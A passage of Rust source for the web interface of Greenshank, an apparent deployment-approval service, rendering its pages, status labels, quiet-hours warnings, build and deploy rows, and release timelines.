    match why.map(str::trim).filter(|w| !w.is_empty()) {
        Some(w) => format!("<p class=\"says\"><span class=\"says-who\">{p} says:</span> <bdi>{}</bdi></p>", esc(w)),
        None => format!("<p class=\"says says-none\">{p} gave no summary of what this does.</p>"),
    }
}

fn capital(host: &str) -> String {
    let mut c = host.chars();
    c.next().map(|f| f.to_uppercase().collect::<String>() + c.as_str()).unwrap_or_default()
}

/// Who asked, in plain words: the configured approver is "You"; anyone else is an agent.
fn asker(by: &str, approver: &str) -> String {
    let name = by.strip_prefix("web:").unwrap_or(by);
    if name == approver { "You".into() } else { format!("An agent ({name})") }
}

/// The machine's quiet hours as one line, if worth saying now. The value is the machine's
/// own clock, so only times after now and within seven days count; anything else — wrong
/// type, past, absurd — counts as absent and nothing is shown. The machine enforces the
/// hours itself; the line only tells the approver before they approve.
fn quiet_line(host: &str, quiet: &Value, now_s: u64) -> Option<String> {
    let counts = |v: &Value| v.as_u64().filter(|v| now_s < *v && *v <= now_s + 7 * 86400);
    let h = esc(&capital(host));
    if let Some(v) = counts(&quiet["until"]) {
        let t = time((v * 1000) as i64);
        return Some(format!("<p>{}</p>", status("warn", "wait", &format!("{h} is in quiet hours until {t}: it refuses deploys until then."))));
    }
    if let Some(v) = counts(&quiet["next_start"]) {
        if v <= now_s + 3600 {
            let t = time((v * 1000) as i64);
            return Some(format!("<p>{}</p>", status("warn", "wait", &format!("Quiet hours start at {t}; a deploy that can't finish before then is refused."))));
        }
        if v <= now_s + 12 * 3600 {
            let t = time((v * 1000) as i64);
            return Some(format!("<p><span class=\"muted\">Next quiet hours start at {t}.</span></p>"));
        }
    }
    None
}

/// The summary line's "when" (deploy-model §6): "now", or that the machine will refuse it when the
/// machine is in its quiet hours and would refuse the install — with the target's quiet
/// hours, "UTC" included, when it has them and they are near. The times follow quiet_line's
/// rule: the machine's own clock, and only times after now and within seven days count.
fn deploy_when(q: Option<&Value>, now_s: u64) -> String {
    let near = |v: &Value| v.as_u64().filter(|v| now_s < *v && *v <= now_s + 7 * 86400);
    if let Some(until) = q.and_then(|x| near(&x["until"])) {
        return format!("refused until {} (quiet hours: approve after then)", time((until * 1000) as i64));
    }
    if let Some(start) = q.and_then(|x| near(&x["next_start"]))
        && start <= now_s + 3600
    {
        return format!("now (quiet hours start {})", time((start * 1000) as i64));
    }
    "now".into()
}

/// A target's verdict in words.
fn outcome_words(o: &str) -> &'static str {
    match o {
        "deployed" => "deployed and healthy",
        "rolled_back" => "unhealthy, rolled back",
        "locked_in_place" => "unhealthy, left in place and locked",
        "rollback_failed" => "unhealthy, and rolling back failed",
        "stuck" => "stopped partway",
        "refused" => "refused by the machine",
        "not_sent" => "not sent",
        "rejected" => "rejected by you",
        "superseded" => "replaced by a newer request you approved",
        "withdrawn" => "withdrawn by whoever asked for it",
        "closed" => "closed: what it needed never deployed",
        "unknown" => "outcome unknown",
        "expired" => "expired before it was approved",
        _ => "finished",
    }
}

/// Outcomes that mean the approver should look.
fn needs_a_look(o: Option<&str>) -> bool {
    matches!(o, Some("rolled_back" | "locked_in_place" | "rollback_failed" | "stuck" | "refused" | "unknown"))
}

const ICONS: &str = r##"<svg class="abs" width="0" height="0" aria-hidden="true">
<symbol id="i-overview" viewBox="0 0 16 16"><rect x="2" y="2" width="5" height="5" rx="1"/><rect x="9" y="2" width="5" height="5" rx="1"/><rect x="2" y="9" width="5" height="5" rx="1"/><rect x="9" y="9" width="5" height="5" rx="1"/></symbol>
<symbol id="i-deploy" viewBox="0 0 16 16"><path d="M8 10V2.5M5 5.5l3-3 3 3"/><path d="M2.5 9.5v3a1 1 0 0 0 1 1h9a1 1 0 0 0 1-1v-3"/></symbol>
<symbol id="i-build" viewBox="0 0 16 16"><path d="M8 1.8l5.5 3v6.4L8 14.2l-5.5-3V4.8z"/><path d="M2.6 4.9L8 8l5.4-3.1M8 8v6"/></symbol>
<symbol id="i-lock" viewBox="0 0 16 16"><rect x="3" y="7" width="10" height="7" rx="1.5"/><path d="M5.5 7V5a2.5 2.5 0 0 1 5 0v2"/></symbol>
<symbol id="i-token" viewBox="0 0 16 16"><circle cx="5.5" cy="10.5" r="3"/><path d="M7.7 8.3L13.5 2.5M11 5l1.8 1.8M12.5 3.5l1.5 1.5"/></symbol>
<symbol id="i-menu" viewBox="0 0 16 16"><path d="M2.5 4.5h11M2.5 8h11M2.5 11.5h11"/></symbol>
<symbol id="i-good" viewBox="0 0 16 16"><circle cx="8" cy="8" r="6"/><path d="M5.5 8.2l1.7 1.7 3.3-3.4"/></symbol>
<symbol id="i-bad" viewBox="0 0 16 16"><circle cx="8" cy="8" r="6"/><path d="M6 6l4 4M10 6l-4 4"/></symbol>
<symbol id="i-wait" viewBox="0 0 16 16"><circle cx="8" cy="8" r="6"/><path d="M8 4.8V8l2 1.5"/></symbol>
<symbol id="i-back" viewBox="0 0 16 16"><path d="M7.5 3.5L3 8l4.5 4.5M3.5 8h9.5"/></symbol>
<symbol id="i-arrow" viewBox="0 0 16 16"><path d="M2.5 8h11M9.5 4l4 4-4 4"/></symbol>
<symbol id="i-chev" viewBox="0 0 16 16"><path d="M6 3.5L10.5 8 6 12.5"/></symbol>
<symbol id="i-server" viewBox="0 0 16 16"><rect x="2" y="2.5" width="12" height="4.5" rx="1"/><rect x="2" y="9" width="12" height="4.5" rx="1"/><path d="M4.5 4.75h.01M4.5 11.25h.01"/></symbol>
<symbol id="i-mesh" viewBox="0 0 16 16"><circle cx="8" cy="3.5" r="1.75"/><circle cx="3.5" cy="12" r="1.75"/><circle cx="12.5" cy="12" r="1.75"/><path d="M7.1 5l-2.7 5.4M8.9 5l2.7 5.4M5.25 12h5.5"/></symbol>
<symbol id="i-pulse" viewBox="0 0 16 16"><path d="M1.5 8.5h3l1.5-3 2.5 6 1.5-3h4.5"/></symbol>
</svg>"##;

/// The house's light/dark switch: the bare half-circle icon (the kit's theme-toggle.svg);
/// the kit's shell script wires it and keeps its label right.
const THEME: &str = "<button type=\"button\" class=\"house-theme-btn\" data-house-theme-toggle aria-label=\"Switch to dark theme\"><svg viewBox=\"0 0 20 20\" width=\"20\" height=\"20\" aria-hidden=\"true\"><circle cx=\"10\" cy=\"10\" r=\"7.25\" fill=\"none\" stroke=\"currentColor\" stroke-width=\"1.5\"/><path d=\"M10 2.75a7.25 7.25 0 0 0 0 14.5z\" fill=\"currentColor\"/></svg></button>";

fn icon(name: &str) -> String {
    format!("<svg class=\"i\" aria-hidden=\"true\"><use href=\"#i-{name}\"/></svg>")
}

/// A whole page on the house kit: the house top bar (the bird and name, the chevron
/// opening the house's services, the places as tabs, who and the theme switch), then `body`
/// inside `main` with the version and host at its foot, and a tab bar at the foot on a phone.
/// `waiting` is the count on Deploys; `mesh` is None on a server with no [mesh], else how many
/// mesh tables wait for the approver, counted on Mesh.
fn page(nav: Nav, title: &str, current: &str, waiting: usize, who: &str, body: &str) -> Html<String> {
    let mesh = nav.mesh;
    // The look: the theme kit's files, else the plain look's. The list of apps goes before
    // kit.js, which reads it, and only beside a kit; with no list, no tag.
    let v = &*ASSET_V;
    let look = match nav.kit {
        Some(k) => format!(
            "<link rel=\"stylesheet\" href=\"/theme/kit.css?v={kv}\"><link rel=\"stylesheet\" href=\"/static/app.css?v={v}\"><script src=\"/theme/kit-theme.js?v={kv}\"></script>{apps}\
             <script src=\"/theme/kit.js?v={kv}\" defer></script>",
            kv = k.v,
            apps = if nav.apps { "<script src=\"/theme/apps.js\"></script>" } else { "" },
        ),
        None => format!(
            "<link rel=\"stylesheet\" href=\"/static/plain.css?v={v}\"><link rel=\"stylesheet\" href=\"/static/app.css?v={v}\"><script src=\"/static/plain.js?v={v}\"></script>"
        ),
    };
    let icon_v = nav.kit.map_or(v.as_str(), |k| k.v.as_str());
    let count = |n: usize| {
        if n > 0 { format!("<span class=\"house-nav-count\"><span aria-hidden=\"true\">{n}</span><span class=\"sr\">, {n} waiting for you</span></span>") } else { String::new() }
    };
    let tables = mesh.unwrap_or(0);
    // The desktop splits the count by where it waits; the phone's Overview lists everything.
    let (badge, mesh_badge, all_badge) = (count(waiting), count(tables), count(waiting + tables));
    // The places, as words in one row, no icons.
    let items: String = [
        ("/", "overview", "Overview"),
        ("/deploys", "deploys", "Deploys"),
        ("/builds", "builds", "Builds"),
        ("/mesh", "mesh", "Mesh"),
        ("/locks", "locks", "Locks"),
        ("/passkeys", "passkeys", "Passkeys"),
    ]
    .iter()
    // A server with no [mesh] has no mesh page to go to.
    .filter(|(_, key, _)| mesh.is_some() || *key != "mesh")
    .map(|(href, key, text)| {
        let cur = if *key == current { " aria-current=\"page\"" } else { "" };
        let extra = match *key {
            "deploys" => badge.as_str(),
            "mesh" => mesh_badge.as_str(),
            _ => "",
        };
        format!("<a class=\"house-nav-tab\" href=\"{href}\"{cur}>{text}{extra}</a>")
    })
    .collect();
    // On a phone, the house's bottom nav instead: the four daily places with icons and words,
    // then More (Mesh, Passkeys, who) in a panel (design C on the phone, B on
    // the desktop). Only one of the two navs is shown at a time.
    let tab = |href: &str, key: &str, icon: &str, text: &str, extra: &str| {
        let cur = if key == current { " aria-current=\"page\"" } else { "" };
        format!("<a class=\"house-bnav-btn\" href=\"{href}\"{cur}><svg class=\"i\" aria-hidden=\"true\"><use href=\"#{icon}\"/></svg><span>{text}{extra}</span></a>")
    };
    let more_cur = if current == "mesh" || current == "passkeys" { " aria-current=\"page\"" } else { "" };
    let more_items: String = [("/mesh", "mesh", "i-mesh", "Mesh"), ("/passkeys", "passkeys", "i-token", "Passkeys")]
        .iter()
        .filter(|(_, key, _, _)| mesh.is_some() || *key != "mesh")
        .map(|(href, key, icon, text)| {
            let cur = if *key == current { " aria-current=\"page\"" } else { "" };
            let extra = if *key == "mesh" { mesh_badge.as_str() } else { "" };
            format!("<li><a href=\"{href}\"{cur}><svg class=\"i\" aria-hidden=\"true\"><use href=\"#{icon}\"/></svg><span>{text}{extra}</span></a></li>")
        })
        .collect();
    let name = esc(&capital(who));
    let tabs = format!(
        "<nav class=\"house-bottom-nav\" aria-label=\"Main\">{}{}{}{}<button type=\"button\" class=\"house-bnav-btn\" popovertarget=\"more\"{more_cur}><svg class=\"i\" aria-hidden=\"true\"><use href=\"#i-menu\"/></svg><span>More{mesh_badge}</span></button></nav>\
         <div id=\"more\" class=\"more\" popover><ul>{more_items}</ul><p>Signed in as <strong>{name}</strong></p></div>",
        tab("/", "overview", "i-overview", "Overview", &all_badge),
        tab("/deploys", "deploys", "i-deploy", "Deploys", ""),
        tab("/builds", "builds", "i-build", "Builds", ""),
        tab("/locks", "locks", "i-lock", "Locks", ""),
    );
    // Each page's body comes as `<main>…</main>`; the shell gives main its classes and its foot.
    let inner = body.strip_prefix("<main>").unwrap_or(body);
    let inner = inner.strip_suffix("</main>").unwrap_or(inner);
    let foot = format!(
        "<div class=\"house-version-foot\"><span>Greenshank <span class=\"mono\">v{}</span> · {}</span><span>Signed in as {name}</span></div>",
        esc(crate::metrics::VERSION),
        // The demo names no real machine, not even the one it runs on.
        if nav.demo { "demo".to_string() } else { format!("on {}", esc(&HOST)) }
    );
    let demo_bar = if nav.demo {
        "<div class=\"demo-bar\" role=\"note\"><strong>Demo</strong> <span>Example projects and machines. Nothing here reaches a machine, and approving is off.</span></div>"
    } else {
        ""
    };
    Html(format!(
        "<!doctype html>\n<html lang=\"en-GB\" data-theme=\"light\" data-app=\"greenshank\"><head><meta charset=\"utf-8\"><meta name=\"viewport\" content=\"width=device-width, initial-scale=1, viewport-fit=cover\">\
         <title>{} · Greenshank</title><link rel=\"icon\" href=\"/static/favicon.svg?v={icon_v}\" type=\"image/svg+xml\">\
         {look}<script src=\"/static/app.js?v={v}\" defer></script></head><body>{ICONS}\
         <a class=\"skip\" href=\"#content\">Skip to content</a><header class=\"house-topbar\"><div class=\"house-topbar-inner\">\
         <div class=\"house-brand-wrap\" data-house-switcher><a class=\"house-brand-link\" href=\"/\" aria-label=\"Greenshank, overview\"><img class=\"house-brand-icon\" src=\"/static/favicon.svg?v={icon_v}\" alt=\"\"><span>Greenshank</span></a>\
         <button type=\"button\" class=\"house-switcher-btn\" data-house-switcher-btn aria-haspopup=\"menu\" aria-expanded=\"false\" aria-controls=\"switcher-menu\" aria-label=\"Switch home service\"><svg class=\"house-chevron\" viewBox=\"0 0 16 16\" width=\"16\" height=\"16\" aria-hidden=\"true\"><path d=\"M4.5 6.25L8 9.75l3.5-3.5\" fill=\"none\" stroke=\"currentColor\" stroke-width=\"1.5\" stroke-linecap=\"round\" stroke-linejoin=\"round\"/></svg></button>\
         <div class=\"house-switcher-menu\" id=\"switcher-menu\" data-house-switcher-menu role=\"menu\" aria-label=\"Switch home service\"></div></div>\
         <nav class=\"house-nav-tabs\" aria-label=\"Main\">{items}</nav><div class=\"house-topbar-right\"><span class=\"house-user\">{name}</span>{THEME}</div></div></header>{demo_bar}\
         <main class=\"house-page\" id=\"content\" tabindex=\"-1\">{inner}{foot}</main>{tabs}</body></html>",
        esc(title),
    ))
}

// --- Data for pages ---------------------------------------------------------------------

/// The Mesh tab: None on a server with no [mesh], else how many tables wait for the approver.
/// What every page's top bar needs from the server: the mesh count (None with no [mesh]) and
/// whether the house's list of apps is served.
#[derive(Clone, Copy, Default)]
struct Nav {
    mesh: Option<usize>,
    apps: bool,
    kit: Option<&'static Kit>,
    /// `gshank-server demo`: the Demo bar, and no real host name at the foot.
    demo: bool,
}

async fn mesh_nav(w: &Web) -> Nav {
    let (apps, kit, demo) = (w.cfg.house_apps.is_some(), w.kit(), w.demo);
    if w.app.mesh.is_none() {
        return Nav { mesh: None, apps, kit, demo };
    }
    let n = w.app.blocking(|c| Ok(usize::from(crate::mesh::waiting(c, now_ms())?.is_some()))).await.unwrap_or(0);
    Nav { mesh: Some(n), apps, kit, demo }
}

/// The largest list of apps served (a list is a few KiB).
const HOUSE_APPS_MAX: u64 = 256 * 1024;
/// Whether the list's last read failed, so a missing file is logged once, not on every page.
static HOUSE_APPS_FAILING: std::sync::atomic::AtomicBool = std::sync::atomic::AtomicBool::new(false);

/// `/theme/apps.js`: the file `[web] house_apps` names, read on each request so a new list
/// needs no restart. Not found when unset, unreadable or too big; the switcher then stays hidden.
async fn house_apps(State(w): State<Web>) -> Response {
    use std::sync::atomic::Ordering::Relaxed;
    let Some(path) = w.cfg.house_apps.clone() else { return StatusCode::NOT_FOUND.into_response() };
    let read = async {
        let len = tokio::fs::metadata(&path).await?.len();
        if len > HOUSE_APPS_MAX {
            return Err(std::io::Error::other(format!("{len} bytes, over {HOUSE_APPS_MAX}")));
        }
        tokio::fs::read_to_string(&path).await
    };
    match read.await {
        Ok(js) => {
            HOUSE_APPS_FAILING.store(false, Relaxed);
            ([(header::CONTENT_TYPE, "text/javascript; charset=utf-8")], js).into_response()
        }
        Err(e) => {
            if !HOUSE_APPS_FAILING.swap(true, Relaxed) {
                eprintln!("gshank-server: [web] house_apps {}: {e}; the house switcher is hidden until it can be read", path.display());
            }
            StatusCode::NOT_FOUND.into_response()
        }
    }
}

/// The mesh table waiting for the approver, if this server has a mesh.
async fn mesh_waiting(w: &Web) -> Option<crate::mesh::Request> {
    w.app.mesh.as_ref()?;
    w.app.blocking(|c| crate::mesh::waiting(c, now_ms())).await.ok().flatten()
}

struct EnvView {
    env: db::Env,
    /// The newest deploy that left its release live, per the server's records.
    live: Option<db::Deployment>,
    /// The newest finished attempt.
    last: Option<db::Deployment>,
}

struct Snapshot {
    envs: Vec<EnvView>,
    deployments: Vec<db::Deployment>,
    builds: Vec<db::Build>,
    /// Root steps, newest first.
    roots: Vec<db::RootStep>,
    /// Each step waiting for approval that can't be approved yet, and why.
    gates: std::collections::BTreeMap<i64, db::AfterDeployment>,
}

/// The deployment gate of each root step still waiting for approval, where it isn't ready.
fn gates_of(c: &rusqlite::Connection, roots: &[db::RootStep]) -> anyhow::Result<std::collections::BTreeMap<i64, db::AfterDeployment>> {
    let mut out = std::collections::BTreeMap::new();
    for r in roots.iter().filter(|r| r.state == "waiting_approval") {
        let g = db::root_step_gate(c, r)?;
        if g != db::AfterDeployment::Ready {
            out.insert(r.id, g);
        }
    }
    Ok(out)
}

async fn snapshot(w: &Web, limit: u32) -> anyhow::Result<Snapshot> {
    snapshot_of(w, limit, None).await
}

/// The snapshot with its deploys, builds and root steps cut to one project's; the envs stay
/// whole, since a deploy row looks its env up there.
async fn snapshot_of(w: &Web, limit: u32, project: Option<String>) -> anyhow::Result<Snapshot> {
    w.app
        .blocking(move |c| {
            // A step whose window closed while it waited is expired before it is counted.
            db::expire_root_steps(c, now_ms(), crate::api::root_step_expiry_ms())?;
            let mut envs = vec![];
            for env in db::envs(c)? {
                let live = db::live_deployment(c, &env.name)?;
                let last = c
                    .query_row(
                        "SELECT id FROM deployments WHERE env = ?1 AND state = 'finished' AND COALESCE(outcome, '') NOT IN ('superseded', 'withdrawn') ORDER BY id DESC LIMIT 1",
                        [&env.name],
                        |r| r.get::<_, i64>(0),
                    )
                    .ok()
                    .and_then(|id| db::deployments(c, Some(id), 1).ok()?.into_iter().next());
                envs.push(EnvView { env, live, last });
            }
            let Some(p) = project else {
                let roots = db::root_steps(c, None, limit)?;
                let gates = gates_of(c, &roots)?;
                return Ok(Snapshot { envs, deployments: db::deployments(c, None, limit)?, builds: db::builds(c, None, limit)?, roots, gates });
            };
            let one = std::collections::BTreeSet::from([p.clone()]);
            let mut roots = db::root_steps(c, None, limit)?;
            roots.retain(|r| r.project == p);
            let gates = gates_of(c, &roots)?;
            Ok(Snapshot { envs, deployments: db::deployments_of(c, Some(&one), limit)?, builds: db::builds_of(c, Some(&one), limit)?, roots, gates })
        })
        .await
}

fn waiting(s: &Snapshot) -> Vec<&db::Deployment> {
    s.deployments.iter().filter(|d| d.state == "waiting_approval").collect()
}

fn waiting_roots(s: &Snapshot) -> Vec<&db::RootStep> {
    s.roots.iter().filter(|r| r.state == "waiting_approval").collect()
}

/// Root steps sent to their host that wait there for the approver to run them.
fn on_host_roots(s: &Snapshot) -> Vec<&db::RootStep> {
    let now = now_ms();
    s.roots.iter().filter(|r| r.waits_on_host(now)).collect()
}

/// Everything waiting for the approver: the badge on Deploys.
fn waiting_n(s: &Snapshot) -> usize {
    waiting(s).len() + waiting_roots(s).len() + on_host_roots(s).len()
}

/// The line the approver runs on a root step's host, in a box they can copy from.
fn run_line() -> &'static str {
    "<code class=\"run-line\">sudo gshank-apply-root run</code>"
}

/// The button that says a root step has run on its host.
fn done_form(id: i64, host: &str) -> String {
    format!(
        "<form class=\"m-8-0-0\" method=\"post\" action=\"/r/{id}/done\"><button class=\"house-btn\" type=\"submit\">{}I've run it on {}</button></form>",
        icon("good"),
        esc(host)
    )
}

/// A deploy held while its machine is busy.
fn held(d: &db::Deployment) -> bool {
    d.state == "queued" && d.message.as_deref().is_some_and(|m| m.starts_with(crate::worker::HELD))
}

fn outcome_status(d: &db::Deployment) -> String {
    match (d.state.as_str(), d.outcome.as_deref()) {
        ("waiting_approval", _) => status("warn", "wait", "Waiting for you"),
        ("queued", _) if held(d) => status("quiet", "wait", "Waiting for its machine"),
        ("queued" | "sending", _) => status("quiet", "wait", "Sending"),
        ("running", _) if waiting_for_you(d) => status("warn", "wait", "Waiting for your root step"),
        ("running", _) => status("quiet", "wait", "Applying"),
        (_, Some("deployed")) => status("good", "good", "Healthy"),
        (_, Some("rolled_back")) => status("bad", "bad", "Rolled back"),
        (_, Some("locked_in_place")) => status("bad", "lock", "Locked in place"),
        (_, Some("rollback_failed")) => status("bad", "bad", "Rollback failed"),
        (_, Some("stuck")) => status("bad", "bad", "Stopped partway"),
        (_, Some("rejected")) => status("quiet", "bad", "Rejected"),
        (_, Some("superseded")) => status("quiet", "bad", "Superseded"),
        (_, Some("withdrawn")) => status("quiet", "bad", "Withdrawn"),
        (_, Some("refused")) => status("bad", "bad", "Refused"),
        (_, Some("not_sent")) => status("quiet", "bad", "Not sent"),
        _ => status("warn", "wait", "Outcome unknown"),
    }
}

/// Which request this is, beyond its release and time: two requests of one release
/// look alike, so every waiting row and review page names "Deployment 72 · build 118 · 7cca335".
fn ident(d: &db::Deployment) -> String {
    let mut out = format!("Deployment {}", d.id);
    if let Some(b) = d.build {
        let _ = write!(out, " · build {b}");
    }
    let short: String = d.commit.chars().take(7).collect();
    if !short.is_empty() {
        let _ = write!(out, " · {}", mono(&short));
    }
    out
}

/// The warning on an older request when a newer one for the same env also waits.
fn newer_tag(newer: Option<i64>) -> String {
    newer.map(|n| format!("<p class=\"newer\">A newer request for this machine is waiting: deployment {n}. Approving that one closes this.</p>")).unwrap_or_default()
}

/// A deploy the build host is holding for the approver's apply-root (its message says so): it is
/// `running`, and a cancel button goes next to it wherever it is shown.
fn waiting_for_you(d: &db::Deployment) -> bool {
    d.state == "running" && d.message.as_deref().is_some_and(|m| m.starts_with("waiting for you on"))
}

/// What the approver runs on the machine for a deploy waiting for its root step, and the number
/// apply-root asks them to type: the machine's seq, not the deployment id (typing the
/// deployment's number, 105 for seq 12, was once told "Left waiting").
fn root_answer(d: &db::Deployment, host: &str) -> String {
    let Some(seq) = d.seq else { return String::new() };
    format!(
        "<div class=\"panel folds\"><div class=\"block\"><p>On {h}, run this, and when it asks for the seq, type <strong class=\"mono\">{seq}</strong> (not {id}, the deployment's number):</p><code class=\"run-line\">sudo /services/greenshank-receive/bin/gshank-apply-root {env}</code></div></div>",
        h = esc(host),
        id = d.id,
        env = esc(&d.env)
    )
}

/// The cancel button for a waiting deploy (docs/apply-root.md §4): a plain form post to
/// the same-origin route, so it works without the page's script. No passkey, like the API
/// call — cancelling is a refusal.
fn cancel_form(id: i64) -> String {
    format!("<form class=\"cancel m-8-0-0\" method=\"post\" action=\"/d/{id}/cancel\"><button class=\"house-btn\" type=\"submit\">Cancel: drop it on the machine</button></form>")
}

fn deploy_row(d: &db::Deployment, envs: &[EnvView], approver: &str) -> String {
    let env = envs.iter().find(|e| e.env.name == d.env).map(|e| &e.env);
    let host = env.map(|e| capital(&e.host)).unwrap_or_else(|| d.env.clone());
    let project = env.map(|e| e.project.as_str()).unwrap_or("");
    let by = match d.decided_by.as_deref() {
        Some(_) if d.outcome.as_deref() == Some("rejected") => "Rejected by you with passkey".to_string(),
        Some(_) => "Approved by you with passkey".to_string(),
        None if d.requested_by == approver => "By you".to_string(),
        None => format!("By an agent ({})", d.requested_by),
    };
    let mut small = format!("{} · {}", ident(d), esc(&by));
    if let Some(t) = deploy_times(d) {
        let _ = write!(small, " · {}", esc(&t));
    }
    if d.hotfix {
        small.push_str(" · hotfix");
    }
    if let Some(m) = d.message.as_deref().filter(|m| !m.is_empty() && d.outcome.as_deref() != Some("deployed")) {
        let _ = write!(small, " · {}", esc(&m.chars().take(140).collect::<String>()));
    }
    let cancel = if waiting_for_you(d) { format!("<div class=\"gs-extra\">{}</div>", cancel_form(d.id)) } else { String::new() };
    format!(
        "<li class=\"go gs-row\"><span>{}</span><span class=\"what\"><a href=\"/d/{}\">{} {} to {}</a><small>{small}</small></span><span class=\"gs-when\">{}</span>{}</li>",
        outcome_status(d),
        d.id,
        esc(project),
        mono(&d.release),
        esc(&host),
        time(d.finished_ms.unwrap_or(d.created_ms)),
        cancel
    )
}

/// A length of time in words: "40 s", "22 min", "1 h 5 min".
fn span(ms: i64) -> String {
    let s = ms.max(0) / 1000;
    match s {
        0..60 => format!("{s} s"),
        60..3600 => format!("{} min", (s + 30) / 60),
        _ => {
            let m = (s + 30) / 60;
            if m % 60 == 0 { format!("{} h", m / 60) } else { format!("{} h {} min", m / 60, m % 60) }
        }
    }
}

/// How long a build waited and ran: "queued 2 min · ran 22 min". A wait under a minute
/// isn't worth a word; builds from before schema 19 have no start, so they show the total.
fn build_times(b: &db::Build, now: i64) -> Option<String> {
    let queued = |to: i64| (to - b.created_ms >= 60_000).then(|| format!("queued {}", span(to - b.created_ms)));
    let both = |q: Option<String>, ran: String| Some(q.map_or(ran.clone(), |q| format!("{q} · {ran}")));
    match (b.started_ms, b.finished_ms) {
        (None, Some(f)) if db::cancelled(b) => queued(f),
        (Some(st), Some(f)) => both(queued(st), format!("ran {}", span(f - st))),
        (None, Some(f)) => Some(format!("took {}", span(f - b.created_ms))),
        (Some(st), None) => both(queued(st), format!("running {}", span(now - st))),
        (None, None) => Some(format!("queued {}", span(now - b.created_ms))),
    }
}

/// How long a deploy waited for you and then took: "waited 3 min for you · took 40 s".
fn deploy_times(d: &db::Deployment) -> Option<String> {
    let f = d.finished_ms?;
    if matches!(d.outcome.as_deref(), Some("rejected" | "superseded" | "withdrawn")) {
        return None;
    }
    match d.decided_ms {
        Some(a) if a - d.created_ms >= 60_000 => Some(format!("waited {} for you · took {}", span(a - d.created_ms), span(f - a))),
        Some(a) => Some(format!("took {}", span(f - a))),
        None => Some(format!("took {}", span(f - d.created_ms))),
    }
}

fn build_row(b: &db::Build) -> String {
    let st = match (b.state.as_str(), b.ok) {
        _ if db::cancelled(b) => status("quiet", "bad", "Cancelled"),
        ("finished", Some(true)) => status("good", "good", "Built"),
        ("finished", _) => status("bad", "bad", "Failed"),
        _ => status("quiet", "wait", "Building"),
    };
    let short = &b.commit[..12.min(b.commit.len())];
    let mut detail = match (b.ok, b.glibc.as_deref()) {
        (Some(true), Some(g)) => format!("Commit {} · needs glibc {}", mono(short), esc(g)),
        _ => format!("Commit {}", mono(short)),
    };
    if let Some(t) = build_times(b, gshank_core::time::now_ms() as i64) {
        let _ = write!(detail, " · {}", esc(&t));
    }
    format!(
        "<li class=\"go gs-row\"><span>{st}</span><span class=\"what\"><a href=\"/b/{}\">{} {} release</a><small>{detail}</small></span><span class=\"gs-when\">{}</span></li>",
        b.id,
        esc(&b.project),
        mono(&b.release),
        time(b.finished_ms.unwrap_or(b.created_ms))
    )
}

fn rows(items: impl Iterator<Item = String>, empty: &str) -> String {
    let items: Vec<String> = items.collect();
    if items.is_empty() { format!("<p class=\"empty-note house-muted\">{}</p>", esc(empty)) } else { format!("<ul class=\"rows\" role=\"list\">{}</ul>", items.join("")) }
}

/// The breadcrumb trail: a link back to `up`, then this page (marked current, not a link).
pub(super) fn crumbs(up_href: &str, up: &str, here: &str) -> String {
    format!(
        "<nav class=\"house-crumbs\" aria-label=\"Breadcrumb\"><a href=\"{}\">{}</a><span aria-hidden=\"true\">›</span><span aria-current=\"page\">{}</span></nav>",
        esc(up_href),
        esc(up),
        esc(here)
    )
}

/// A panel: its head (a title, and a note or link on the right), then `inner`.
fn panel(id: &str, title: &str, aside: &str, inner: &str) -> String {
    format!("<section class=\"panel\"><div class=\"panel-head\"><h2 id=\"{id}\">{title}</h2>{aside}</div>{inner}</section>")
}

/// A section of a list page under the house's small-capitals label: `title`, then
/// `inner`, with no box around it.
fn listed(id: &str, title: &str, inner: &str) -> String {
    format!("<section class=\"gs-listed\" aria-labelledby=\"{id}\"><h2 class=\"house-eyebrow\" id=\"{id}\">{title}</h2>{inner}</section>")
}

/// Outcomes after which a release reached the machine: these make a machine's timeline.
fn reached(o: Option<&str>) -> bool {
    matches!(o, Some("deployed" | "rolled_back" | "locked_in_place" | "rollback_failed" | "stuck"))
}

/// A machine's last few releases as a row of dots (oldest first): each deploy that reached
/// it (the last three), then the one held at the gate, if any. A phone shows three in all:
/// any before the last three are marked older, which the kit hides on a phone.
fn timeline(host: &str, history: &[&db::Deployment], live: Option<i64>, held: Option<&db::Deployment>) -> String {
    let mut nodes = Vec::new();
    let recent: Vec<&&db::Deployment> = history.iter().filter(|d| reached(d.outcome.as_deref())).take(3).collect();
    for d in recent.into_iter().rev() {
        let ok = d.outcome.as_deref() == Some("deployed");
        let is_live = live == Some(d.id);
        let dot = if is_live {
            " live"
        } else if !ok {
            " bad"
        } else {
            ""
        };
        let how = match (ok, d.decided_by.is_some()) {
            (false, _) => outcome_words(d.outcome.as_deref().unwrap_or("")).to_string(),
            (true, true) => "approved with your passkey".into(),
            (true, false) => "deployed without a passkey".into(),
        };
        let small = match d.outcome.as_deref() {
            _ if is_live => "<small>live</small>".to_string(),
            Some("deployed") => format!("<small>{}</small>", date(d.finished_ms.unwrap_or(d.created_ms))),
            Some("rolled_back") => "<small class=\"bad\">rolled back</small>".into(),
            Some("locked_in_place") => "<small class=\"bad\">locked</small>".into(),
            Some("rollback_failed") => "<small class=\"bad\">rollback failed</small>".into(),
            _ => "<small class=\"bad\">stopped</small>".into(),
        };
        let name = if is_live { format!("<b>{}</b>", esc(&d.release)) } else { format!("<span>{}</span>", esc(&d.release)) };
        nodes.push(format!("<span class=\"house-tl-dot{dot}\"></span>{name}{small}<span class=\"sr\">{}{}</span>", esc(&how), if is_live { ", live now" } else { "" }));
    }
    if let Some(d) = held {
        nodes.push(format!("<span class=\"house-tl-dot wait\"></span><span>{}</span><small class=\"warn\">waiting for you</small>", esc(&d.release)));
    }
    if nodes.is_empty() {
        return "<div class=\"house-muted gs-tl-none\">Nothing deployed by Greenshank yet</div>".into();
    }
    let older = nodes.len().saturating_sub(3);
    let mut out = String::new();
    for (i, n) in nodes.iter().enumerate() {
        let old = if i < older { " house-tl-older" } else { "" };
        if i > 0 {
            // The line into a node hides with it, so the phone's three start clean.
            let _ = write!(out, "<div class=\"house-tl-conn{}\" aria-hidden=\"true\"></div>", if i <= older { " house-tl-older" } else { "" });
        }
        let _ = write!(out, "<div class=\"house-tl-node{old}\" role=\"listitem\">{n}</div>");
    }
    format!("<div class=\"house-tl\" role=\"list\" aria-label=\"{}: recent releases, oldest first\">{out}</div>", esc(host))
}

fn who(h: &HeaderMap) -> String {
    h.get("remote-user").and_then(|v| v.to_str().ok()).unwrap_or("").to_string()
}

/// Any other address: a page that says so, in the shell, rather than a blank 404.
async fn not_found(State(w): State<Web>, h: HeaderMap) -> Response {
